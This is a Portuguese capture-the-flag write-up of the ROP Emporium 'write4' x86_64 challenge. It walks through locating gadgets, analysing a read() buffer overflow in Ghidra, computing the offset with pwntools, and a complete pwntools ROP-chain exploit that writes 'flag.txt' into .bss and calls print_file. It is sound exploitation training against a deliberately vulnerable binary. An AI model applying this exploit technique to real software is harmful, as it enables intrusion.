# ROP Emporium – Write4 (x86_64)
Write-up técnico do processo de exploração do desafio write4, da plataforma ROP Emporium.

## Objetivo do desafio
O desafio write4 é a evolução natural do callme: a string `"/bin/cat flag.txt"` não existe mais no binário. O enunciado deixa claro o caminho: existe uma função `print_file()` acessível via PLT que recebe um nome de arquivo como argumento. O trabalho, então, é duplo:
1. Escrever a string `"flag.txt"` em algum lugar gravável da memória do processo (já que ela não vem pronta no binário).
2. Montar uma ROP chain que chame `print_file()` passando o endereço dessa string como primeiro argumento (`rdi`).

A diferença em relação aos desafios anteriores é que, aqui, a escrita na memória não é feita por uma função de biblioteca (como `gets` ou `fgets` fariam indiretamente) — ela é feita por um gadget de escrita, do tipo `mov [reg], reg`.

## 1. Checagem inicial — checksec
```text
$ checksec --file=./write4
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified       Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   RW-RUNPATH   65 Symbols        No    0               0               ./write4
```

- No PIE → os endereços de código e de dados são fixos entre execuções, o que permite hardcodar endereços de gadgets e de seções diretamente no exploit.
- NX enabled → a stack não é executável, por isso a necessidade de ROP (não dá pra simplesmente injetar shellcode).

## 2. O enunciado, resumido
O texto do desafio (ROP Emporium) explica, em linhas gerais, que:
- A lógica de impressão foi movida para uma biblioteca separada, para dificultar a solução alternativa usada no callme.
- Existe uma entrada PLT para `print_file()` no binário, que basta ser chamada com o nome de um arquivo (`"flag.txt"`) como primeiro argumento.
- O desafio não deve ser resolvido usando funcionalidade pronta de escrita (como ocorre em outros desafios da série) — a ideia é usar um gadget de escrita do tipo `mov [reg], reg`.
- Cabe a quem resolve decidir onde escrever a string, estudando as seções do ELF e suas permissões.

## 3. Mapeando as seções do binário (GDB)
```text
(gdb) info files
Entry point: 0x400520
...
0x0000000000600ff0 - 0x0000000000601000 is .got
0x0000000000601000 - 0x0000000000601028 is .got.plt
0x0000000000601028 - 0x0000000000601038 is .data
0x0000000000601038 - 0x0000000000601040 is .bss
```

A `.bss` é a candidata natural para hospedar a string: é uma seção gravável, destinada a variáveis não inicializadas (ou inicializadas em zero).
Um detalhe que só fica claro ao olhar os limites exatos: essa `.bss` vai de `0x601038` a `0x601040` — ou seja, apenas 8 bytes disponíveis. Isso bate exatamente com o tamanho de `"flag.txt"`.

## 4. Gadget de escrita (`mov`)
```text
$ ROPgadget --binary ./write4 | grep "mov"
...
0x0000000000400628 : mov qword ptr [r14], r15 ; ret
...
```

Entre os gadgets de `mov` disponíveis, `mov qword ptr [r14], r15 ; ret` é o mais direto: ele escreve o conteúdo de `r15` no endereço apontado por `r14`, depois retorna. É exatamente o primitivo de escrita que o enunciado pede.
Para usá-lo, só falta controlar `r14` (endereço de destino) e `r15` (valor a escrever).

## 5. Gadget para pop `r14` e `r15`
```text
$ ROPgadget --binary ./write4 | grep "pop"
...
0x0000000000400690 : pop r14 ; pop r15 ; ret
...
```

`pop r14 ; pop r15 ; ret` resolve o problema em uma única peça: empilhando o endereço do `.bss` e depois os 8 bytes de `"flag.txt"` na pilha, esse gadget carrega `r14` e `r15` com os valores corretos antes de cair no gadget de `mov`.

## 6. Análise estática no Ghidra
`main`, no binário principal:
```c
undefined8 main(void)
{
  pwnme();
  return 0;
}
```

`pwnme`, também no binário principal — decompilação quebrada:
```c
void pwnme(void)
{
  /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}
```

Isso acontece porque `pwnme` (e `print_file`) não vivem no binário `write4` — elas foram movidas para uma biblioteca separada, exatamente como o enunciado avisa. Carregando o `.so` da biblioteca no Ghidra, a função real aparece:
```c
void pwnme(void)
{
  undefined1 local_28 [32];
  setvbuf(_stdout,(char *)0x0,2,0);
  puts("write4 by ROP Emporium");
  puts("x86_64\n");
  memset(local_28,0,0x20);
  puts("Go ahead and give me the input already!\n");
  printf("> ");
  read(0,local_28,0x200);
  puts("Thank you!");
  return;
}
```

O bug é um buffer overflow clássico: `local_28` tem 32 bytes, mas `read()` aceita até `0x200` (512) bytes de entrada, sem nenhuma checagem de limite — dá para sobrescrever tudo até o endereço de retorno e além.

`print_file`, confirmando o que o enunciado promete:
```c
void print_file(char *param_1)
{
  char local_38 [40];
  FILE *local_10;
  local_10 = (FILE *)0x0;
  local_10 = fopen(param_1,"r");
  if (local_10 == (FILE *)0x0) {
    printf("Failed to open file: %s\n",param_1);
    exit(1);
  }
  fgets(local_38,0x21,local_10);
  puts(local_38);
  fclose(local_10);
  return;
}
```

Ou seja: `print_file()` simplesmente abre o arquivo recebido como argumento e imprime seu conteúdo. Basta chegar até ela com um ponteiro válido para a string `"flag.txt"`.

## 7. Endereço de `print_file` (PLT vs GOT)
```text
$ objdump -d write4 | grep print_file
0000000000400510 <print_file@plt>:
  400510:       ff 25 0a 0b 20 00       jmp    *0x200b0a(%rip)        # 601020 <print_file>
  400620:       e8 eb fe ff ff          call   400510 <print_file@plt>
```

Aqui vale destacar a diferença entre os dois endereços:
- `0x400510` é o stub da PLT (`print_file@plt`) — o ponto de entrada que qualquer chamador deve usar.
- `0x601020` é a entrada correspondente na GOT.plt, onde fica o endereço real da função (resolvido em tempo de execução pelo linker dinâmico).

Para a ROP chain, o endereço certo a usar é o da PLT (`0x400510`): é ele quem cuida da resolução dinâmica e salta para o código real de `print_file`, exatamente como aconteceria numa chamada normal em C.

## 8. Gadget para o argumento (`rdi`)
```text
$ ROPgadget --binary ./write4 | grep "rdi"
0x0000000000400693 : pop rdi ; ret
```

Na convenção de chamada do x86_64 (System V ABI), o primeiro argumento de uma função vai em `rdi`. Esse gadget simples resolve a parte de passar o endereço da string `.bss` como argumento de `print_file`.

### Calculando o Offset
Para calcular o offset, foi necessário isso:

```python
from pwn import *

# Gera o padrão de 200 bytes
padrao = cyclic(200, n=8) # manda 200 bytes em grupos de 8 antes de mudar a repitição. de 8 em 8 

# Roda o programa e manda o padrão
p = process('./write4')
p.sendline(padrao)
p.wait() # Espera ele travar

core = p.corefile # salva o arquivo do core dump nessa variavel para armazenar o ultimo estado da memoria antes do erro
offset = cyclic_find(core.read(core.rsp, 8), n=8) 
print(f"O offset exato é: {offset}")
# core.read apenas serve para exibir algo do core( que armazena exatamente o estado da memoria e aonde o registrador rsp ( ou rip) estava quando deu o erro.  core.rsp serve para ir diretamente até onde o registrador estava e ler os 8 bytes ou 4 que estavam lá. já cyclic serve para procurar aonde estavam esses 8 bytes na sequencia que o cyclic colocou lá na entrada. procurando de 8 em 8 
```

Saída da execução:
```text
   python3 TestarOfset.py                  
[+] Starting local process './write4': pid 120007
[*] Process './write4' stopped with exit code -11 (SIGSEGV) (pid 120007)
[+] Parsing corefile...: Done
[*] '/home/kali/Desktop/Desafios/core.120007'
    Arch:      amd64-64-little
    RIP:       0x7f7622600942
    RSP:       0x7fffee2f6d18
    Exe:       '/home/kali/Desktop/Desafios/write4' (0x400000)
    Fault:     0x6161616161616166
O offset exato é: 40
```

## 9. Montando a ROP chain
Com todas as peças na mão:

| Endereço | Gadget / dado | Papel |
| --- | --- | --- |
| 0x400690 | pop r14 ; pop r15 ; ret | Carrega endereço de destino e valor a escrever |
| 0x601038 | .bss | Destino da escrita (valor de r14) |
| "flag.txt" | 8 bytes | Valor a escrever (valor de r15) |
| 0x400628 | mov qword ptr [r14], r15 ; ret | Executa a escrita |
| 0x400693 | pop rdi ; ret | Carrega o argumento de print_file |
| 0x601038 | .bss | Endereço da string "flag.txt" já escrita |
| 0x400510 | print_file@plt | Chama a função que lê e imprime o arquivo |

Script final, em Python com pwntools:
```python
from pwn import *

# Endereços
bss = 0x00601038
pop_r14_r15 = 0x0000000000400690
mov_r14_r15 = 0x0000000000400628
pop_rdi     = 0x0000000000400693
print_file  = 0x0000000000400510

# Offset até o RIP
offset = 40

# Montando o payload
payload = b''
payload += b'A' * offset

# Escreve "flag.txt" no .bss
payload += p64(pop_r14_r15)
payload += p64(bss)
payload += b'flag.txt'  # Exatos 8 bytes
payload += p64(mov_r14_r15)

# Chama print_file(bss)
payload += p64(pop_rdi)
payload += p64(bss)
payload += p64(print_file)

# Executa
elf = ELF('./write4')
p = process('./write4')

# Recebe a mensagem inicial
p.recvuntil(b'input already!\n')

# Envia o payload
p.sendline(payload)

# Recebe o resultado
print(p.recvall(timeout=2).decode())
```
## Conclusão
O desafio write4 ensina uma técnica fundamental em exploração binária: a capacidade de injetar dados arbitrários na memória do processo usando apenas gadgets ROP, sem depender de strings já presentes no binário ou de funções prontas de leitura (como read ou fgets).
O raciocínio para resolver o desafio seguiu uma sequência lógica de etapas:

    Identificar o objetivo: chamar print_file() passando "flag.txt" como argumento. Como a string não existe no binário, é necessário escrevê-la manualmente em algum lugar da memória.
    Escolher o destino: a seção .bss (0x00601038) é um local gravável com espaço suficiente (8 bytes) para armazenar exatamente a string "flag.txt".
    Encontrar o gadget de escrita: mov qword ptr [r14], r15 ; ret (0x400628) permite escrever o conteúdo de r15 no endereço apontado por r14.
    Controlar os registradores: o gadget pop r14 ; pop r15 ; ret (0x400690) carrega os valores desejados da pilha para r14 (endereço da .bss) e r15 (a string "flag.txt").
    Passar o argumento: o gadget pop rdi ; ret (0x400693) coloca o endereço da .bss em rdi, seguindo a convenção de chamada do x86_64, para então chamar print_file@plt (0x400510).
    
## Observação sobre a arquitetura MIPS
O enunciado original também menciona a versão MIPS do desafio e o cuidado com o branch delay slot — isso é específico da variante MIPS do ROP Emporium e não se aplica à análise acima, que trata exclusivamente da versão x86_64.
